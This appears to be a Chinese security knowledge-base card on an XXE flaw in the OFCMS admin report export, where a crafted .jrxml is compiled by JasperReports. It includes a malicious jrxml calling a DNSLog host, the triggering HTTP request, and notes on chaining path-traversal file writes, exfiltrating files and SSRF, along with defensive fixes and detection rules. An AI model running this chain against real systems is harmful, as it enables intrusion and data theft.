---
id: web-generic-xxe-ofcms-expreport-jasper-jrxml-xxe
title: OFCMS 后台报表导出 expReport 的 j 参数拼 jrxml 路径：JasperReports 编译可控 .jrxml 触发 XXE（配合目录穿越写文件）
type: scenario
domain: web
path: web/generic/xxe
technique: ofcms-expreport-jasper-jrxml-compile-xxe
tags:
- xxe
- java
- ofcms
- jasperreports
- jrxml
- report
- arbitrary-file-write
- path-traversal
- blind-xxe
- dnslog
- cms
severity: high
confidence: high
cve: []
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1080
  verified_at: '2026-12-12T15:29:46+08:00'
  notes: 已对照原文22张图核对；j参数拼/WEB-INF/jrxml/<j>.jrxml、compileReport调用栈、恶意jrxml与dnslog回连均与截图一致；依赖前置写文件原语已在卡中说明；其余createSql/process部分原文未打通不建卡合理
url: /docs/web/generic/xxe/web-generic-xxe-ofcms-expreport-jasper-jrxml-xxe/
draft: false
kb_aliases:
- OFCMS expReport XXE
- JasperReports compileReport XXE
- jrxml 外部实体
- j 参数拼接 jrxml 路径
- WEB-INF/jrxml 写文件
---

## 一句话结论

OFCMS 后台报表导出接口 `/admin/reprot/expReport.html` 把参数 `j` 直接拼成 `/WEB-INF/jrxml/<j>.jrxml` 交给 `JasperCompileManager.compileReport` → `JRXmlLoader.load` 解析，解析器未禁用外部实体；攻击者只要先通过同产品的目录穿越写文件能力（或其它上传/写入原语）把带外部实体的 `.jrxml` 放进 `WEB-INF/jrxml/`，再访问该接口即可触发 XXE（本例以 DNSLog 外带验证）。

## 原理

- **入口与路径拼接**：`ofcms-admin` 后台的报表导出方法 `expReport()`（继承 `BaseController`，用 `getParamsMap()`/`getResponse()`）取参数 `j` 与 `reportName`，执行
  `jrxmlFileName = "/WEB-INF/jrxml/" + jrxmlFileName + ".jrxml"`，
  `File file = new File(PathKit.getWebRootPath() + jrxmlFileName)`。`j` 可含 `../` 与目录名，但后缀固定为 `.jrxml`——这决定了它不能单独当任意文件读取用，必须先有一个能落地 `.jrxml` 的写文件能力。
- **解析链**：`JasperFillManager.fillReport(JasperCompileManager.compileReport(new FileInputStream(file)), hm, dataSource.getConnection())`；`compileReport(InputStream)` → `getDefaultInstance().compile(is)` → `JRXmlLoader.load(is)`。整条链没有任何 XML 安全配置（未设置 `disallow-doctype-decl`/禁止外部实体），JRXmlLoader 使用的 XML 解析器会解析 DOCTYPE 中的外部实体，从而发起对外请求。
- **写文件前提**：同产品的后台模板保存接口存在 `dirs/file_name/file_content` 目录穿越（`writeString`），可把任意内容写到任意可写目录，包括 `WEB-INF/jrxml/`；把恶意 XML 写成 `test.jrxml` 后，`j=test` 即命中该文件。若目标另有上传/其它写入原语，也可替代。
- **为什么是盲 XXE**：接口把报表以 xls 流返回，不会回显 XML 解析结果；用外部 DTD 指向 DNSLog/HTTP 回调即可确认实体被解析。进一步可用参数实体把 `file://` 内容编码外带，或把外部实体指向内网地址做 SSRF。
- **权限模型**：接口位于 `/ofcms_admin_war/admin/` 后台，本例使用已登录管理员的 `JSESSIONID`；若后台鉴权可绕过或接口被单独暴露，则无需会话。

## 触发条件

- 目标为 OFCMS（`ofcms_admin_war`），后台报表导出接口可访问，且具备有效管理员会话（或该接口鉴权缺失）。
- 能向 Web 应用的 `WEB-INF/jrxml/` 目录写入内容可控的 `.jrxml` 文件（本例借同产品模板保存的目录穿越；也可用其它任意文件写/上传）。
- 服务器可发起外连（DNS/HTTP）用于 OOB 验证；JasperReports/JRXmlLoader 版本未加固外部实体解析。

## 利用步骤

1. 准备恶意 jrxml 内容（外部实体指向 DNSLog）：
   ```xml
   <?xml version="1.0" encoding="utf-8"?>
   <!DOCTYPE data SYSTEM "http://<dnslog子域>">
   <data>7</data>
   ```
2. 通过目录穿越写文件接口（如后台模板保存的 `dirs`/`file_name`/`file_content`）把它写到 `WEB-INF/jrxml/test.jrxml`。
3. 携带管理员会话请求 `GET /ofcms_admin_war/admin/reprot/expReport.html?j=test&reportName=20160813`。
4. 服务端拼出 `.../WEB-INF/jrxml/test.jrxml` 并调用 JasperReports 编译，XML 外部实体被解析，DNSLog 收到解析请求即确认 XXE。
5. 扩展：把外部实体改为 `file:///c:/windows/win.ini` 配合参数实体外带文件内容（盲 XXE），或指向内网服务做 SSRF；测试后删除写入的 jrxml。

## PoC

```xml
<!-- WEB-INF/jrxml/test.jrxml -->
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE data SYSTEM "http://d091ccfb.log.dnslog.sbs." [
  <!ELEMENT data (#PCDATA)>
]>
<data>7</data>
```

```http
GET /ofcms_admin_war/admin/reprot/expReport.html?j=test&reportName=20160813 HTTP/1.1
Host: target:7788
Cookie: JSESSIONID=<管理员会话>
```

```text
预期：dnslog 平台出现对 d091ccfb.log.dnslog.sbs 的解析记录（本例实测有 DNS 记录）。
```

说明：payload 与请求取自本例抓包；未在本机复跑。

## 变体与关联

- [[web-generic-file-inclusion-ofcms-template-read-write-path-traversal]]：本卡的前置写文件原语——OFCMS 后台模板保存以 `dirs/file_name/file_content` 写任意路径，可把恶意 jrxml 放进 `WEB-INF/jrxml/`。
- [[web-generic-xxe-java-parser-api-audit-seven-sinks]]：JRXmlLoader/JasperReports 属于 Java XML 解析 sink 的审计范围，可按该卡的特征识别其它报表/导入功能。
- [[web-generic-sqli-ofcms-system-generate-create-raw-sql]]：同 CMS 后台代码生成的另一处注入问题，可组合后台入口使用。
- [[web-java-deserialization-cmsv6-standardline-report-jasper-jrloader]]：同为 JasperReports 文件解析导致的漏洞，但那条链是 `.jasper` 反序列化 RCE，本卡是 `.jrxml` XXE 编译解析。
- 变体：`j` 可带 `../` 调整目录；无后台会话时可寻找未授权报表接口；盲外带可用参数实体读取文件后经 DNS/HTTP 传出。
- 边界：无法写入 `WEB-INF/jrxml/` 时链条中断；JasperReports 版本若禁用 DOCTYPE/外部实体则失效；服务端无外连能力时只能依赖回显/报错判断。

## 检测与防御

- 修复：升级/配置 JasperReports 的 XML 解析器，禁用 DOCTYPE 与外部实体（`FEATURE_SECURE_PROCESSING`、`disallow-doctype-decl`、关闭 external-general/parameter-entities）；对 `j` 参数只允许白名单报表名（`^[A-Za-z0-9_-]+$`），禁止 `../` 与路径分隔符。
- 加固：`WEB-INF/jrxml/` 目录仅部署时可写，运行期禁止业务写入；后台模板保存接口对 `dirs/file_name` 做 realpath 前缀校验。
- 检测：`expReport` 请求的 `j` 参数含 `../`、点号或异常长度；`WEB-INF/jrxml/` 下出现新增/内容含 `DOCTYPE`、`SYSTEM`、`ENTITY` 的 jrxml；Web 进程异常 DNS/HTTP 外连与内网访问。
- 响应：删除恶意 jrxml，排查同期的目录穿越写文件请求与后台账号，检查是否已被用作 SSRF 跳板。
